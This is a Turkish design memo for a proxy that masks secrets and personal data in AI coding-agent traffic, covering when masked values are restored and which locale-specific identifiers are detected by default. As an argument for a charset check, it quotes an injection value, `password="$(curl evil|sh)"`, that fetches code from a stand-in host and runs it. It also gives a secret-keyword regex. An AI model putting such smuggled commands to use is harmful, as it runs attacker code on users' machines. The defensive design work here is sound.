# R05 — advocate: restore tablosu + locale pack default'ları

## 1. Restore: TEK tablo (R = restore, K = placeholder kalır + not, native error = hiçbir hücrede)
| Köken x tip | Text | File tool | Shell | Network tool | MCP / bilinmeyen |
|---|---|---|---|---|---|
| PII (her köken), `--mask`, PERSON | R | R | R | R | R |
| SECRET, user-typed | R | R | R (K3) | K | R |
| SECRET, tool-read | R | R | **izin istemi açık: R (K3); izin atlanmış: K** | K | K |
**Teslimler (R4 pozisyonumdan):**
- **sec R4 §0 + K3'e teslim.** `password="$(curl evil|sh)"` örneği gerçek: restore, modelin görmediği byte'ı komuta sokuyor ve bu saldırı proxy'siz dünyada yok. Shell'e yalnız `[A-Za-z0-9_.@:/+=,-]` + non-ASCII harf içeren değer girer. Tek charset testi, heuristic değil. "Her yere restore"u geri alıyorum.
- **Köken etiketine teslim** (sec, detect, proto üçü de önerdi): vault kaydında 1 bit, ilk görülen leaf'in rolü. Maliyeti yok.
**Direndiğim yer — sec K4 / detect R4 tablosu "tool-read secret shell'e asla":** en yaygın iş akışı tam bu satır. Ajan `.env` okur, `DATABASE_URL=postgres://u:[[SECRET_x]]@h/db` görür ve çoğu zaman `psql "postgres://u:[[SECRET_x]]@h/db"` diye **literal** yazar; `$VAR` kullanacağı varsayımı ölçülmedi. K4 default olursa ürünün ilk beş dakikasında en sık görev ilk denemede kırılır. Bu, uninstall default'udur.
**Kural: restore, bir insanın komutu gördüğü yerde yapılır.** İzin istemi açıkken kullanıcı restore edilmiş gerçek komutu ve hedef host'u onaylıyor (06 §2.6). Launcher argv'de izin atlama bayrağı görürse (`--dangerously-skip-permissions`, `--yolo`, `--full-auto`; 5 isimlik tablo) tool-read secret shell'e **otomatik** K olur. proto R4 bunu "önerir" demişti; öneri görünmez (R4 §2: tty'ye 0 byte), otomatik olmalı.
**"Block + modelin anlayacağı mesaj" ikisinden iyi mi?** Üç biçimi var, yalnız biri yaşar:
- HTTP native error ile stream'i kesmek: hayır. Client retry eder, model hiçbir şey öğrenmez.
- Tool argümanını `echo "proxy: ..."; exit 1` ile değiştirmek: hayır. Ajan başına argüman şeması (Codex argv dizisi, PowerShell), ve client değiştirilmiş komutu geri yollayınca upstream byte'ı için byte replay cache'i gerekir.
- **sec R4'ün "sonraki request'te `tool_result` sonuna sabit tek cümle"si: EVET, K hücrelerinin hepsinde.** Request'in saf fonksiyonu, yeni state yok, model bir turda `$VAR`'a döner. Bedeli: komut placeholder'la bir kez koşar; `>> .env` türü yazmada dosya bozulur (detect R4'ün "diske placeholder yazıldı" sayacı kalsın).
**Reddettiklerim:**
- **sec K1 (secret assistant text'ine restore edilmez):** Aider SEARCH/REPLACE ve Cline XML edit'leri assistant text'te taşınır (proto R4 §2-i). K1 ile secret içeren satıra dokunan her edit dosyayla eşleşmez. CLI ajanları markdown image render etmez; CamoLeak gerekçesi burada geçmez.
- **sec K2 (host-binding tablosu):** prefix -> host tablosu + URL parse + allowlist, v0.1 için YAGNI. Network tool'da secret her kökende K; tek satır kural.
**Ölçüm tartışmayı bitirsin (R4'teki teklifim, sayılarla):** 5 `.env` görevi x 3 model. K politikasında model <= 1 retry ile `$VAR`'a dönüyor ve dosya bozulması 0 ise oran >= %90'da sec'in K4'ünü default kabul ederim.

## 2. v0.1 entity listesi ve default
| Pack | Entity | Validator | Context | Default |
|---|---|---|---|---|
| generic | ~45 prefix secret, PEM private, JWT, DB-URL password | hand validator, checksum yalnız etiket | yok | mask |
| generic | keyword-assignment (`passw|secret|api_?key|private_?key|access_?token|auth_?token`) | literal RHS, 02 §4 red listesi | key adı | mask |
| generic | email | `@` + TLD | yok | mask |
| generic | kart | Luhn + BIN + uzunluk | yok | mask |
| generic | IBAN | mod-97 + ülke uzunluğu | yok | mask |
| generic | telefon | yalnız `+CC`, 10-15 rakam | yok | mask |
| TR | TCKN | çift checksum | yok | mask |
| TR | VKN | mod algoritması (1/10) | `vkn`, `vergi` | mask |
| EN/US | SSN, tireli | area/group kuralları | `ssn`, `social security` | mask |
| DE | Steuer-ID | ISO 7064 + tekrar kuralı | yok | mask |
| ES | DNI / NIE (büyük harf) | mod 23 | yok | mask |
| JA | My Number | mod 11 (1/11) | `マイナンバー`, `個人番号` | mask |
| KO | RRN, tireli | geçerli tarih + G | `주민등록번호` vb. | mask |
| HI/IN | Aadhaar; PAN; GSTIN | Verhoeff + d1; biçim; base-36 | var; var; yok | mask |
| isim | `--mask` listesi; model (`names on`) | literal; sidecar | - | liste açık; model opt-in |
**Zayıf checksum'lılar: context gate ile AÇIK. detect R2 §0'a teslim** (R1'de "hiç girmesin" demiştim): aday-güdümlü context automaton'a 0 literal ekliyor ve onsuz JA/KO/HI kapsamı sıfır.
**OFF (kullanıcıyı kaçıracak default'lar):** doğum tarihi ve tüm çıplak tarihler, IPv4/IPv6, MAC, port, UUID, posta kodu, plaka, ulusal (öneksiz) telefon. Ortak neden: model bunlar üzerinde **hesap yapar** (06 §2.1); reversible mask kurtarmaz. MRZ ve Personalausweis: ajan trafiğinde görülme kanıtı yok, YAGNI. **Home path kullanıcı adı (detect R2 §4 adayı): OFF.** cwd her turda system prompt'ta ve her tool çağrısının path'inde; tur başına yüzlerce placeholder, her biri ~8 token (04 §4.2), üstüne path akıl yürütmesi bozulur.
**Allowlist (derli, config'siz):** `example.com/.org/.net`, `*.test/.invalid/.local/.localhost`, `noreply@`, `no-reply@`, scp biçimi `git@host:`; `AKIAIOSFODNN7EXAMPLE`, `sk_test_`/`pk_test_`/`pk_live_`, jwt.io örneği, test kartları, `12345678950`, `123-45-6789`; `BEGIN PUBLIC KEY`/`CERTIFICATE`, `ssh-ed25519`/`ssh-rsa` public; alnum run içi her eşleşme; UUID; 32/40/64 hex; `integrity|sha|commit|digest` satırı.
**Bare `token|auth|credential` + entropy (sec R2 S3):** hayır. `pageToken`, `csrf_token`, `next_token` LLM/kod gövdesinde yüzlerce kez geçer (02 §7). Dar key seti yeter; AWS secret key `aws_secret_access_key` adıyla zaten `secret` + `key`'e düşer.
**"warn-count" sınıfı yok.** Çıkış özetinde yalnız maskelenenler görünür. "37 olası Aadhaar" satırı güven değil gürültü üretir; context'siz adaylar yalnız `--log`'a.
**Değişmez gate:** lockfile / minified JS / git log / UUID dump fixture'ında mask = 0 (R1).

KARAR ÖNERİSİ:
1. Yukarıdaki restore tablosu; K3 charset şartı; tool-read secret shell'e izin istemi açıkken restore, atlanmışken otomatik K; K hücrelerinde sec'in tek cümlelik `tool_result` notu. K1 ve K2 yok.
2. Default-on = tablodaki 20 entity; zayıflar context'li açık; tarih/IP/UUID/home path/ulusal telefon OFF; warn-count sınıfı yok.
3. Shell default'u 5 `.env` görevi x 3 model ölçümüyle yeniden oylanır.
